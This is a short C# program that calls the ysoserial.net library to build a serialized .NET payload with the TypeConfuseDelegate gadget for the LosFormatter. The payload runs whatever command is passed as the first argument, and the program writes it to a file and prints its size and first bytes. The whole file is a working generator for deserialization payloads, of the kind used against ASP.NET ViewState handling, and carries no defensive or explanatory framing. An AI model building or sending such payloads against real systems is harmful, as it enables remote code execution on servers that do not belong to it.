using System;
using System.IO;
using ysoserial.Helpers;
using ysoserial.Generators;

class GenPayload {
    static void Main(string[] args) {
        var ia = new InputArgs();
        ia.Cmd = args[0];
        ia.Minify = true;
        ia.UseSimpleType = true;
        var g = new TypeConfuseDelegateGenerator();
        byte[] payload = (byte[])g.GenerateWithNoTest("LosFormatter", ia);
        File.WriteAllBytes(args[1], payload);
        Console.WriteLine("payload bytes=" + payload.Length + " head=" + BitConverter.ToString(payload, 0, Math.Min(8, payload.Length)));
    }
}
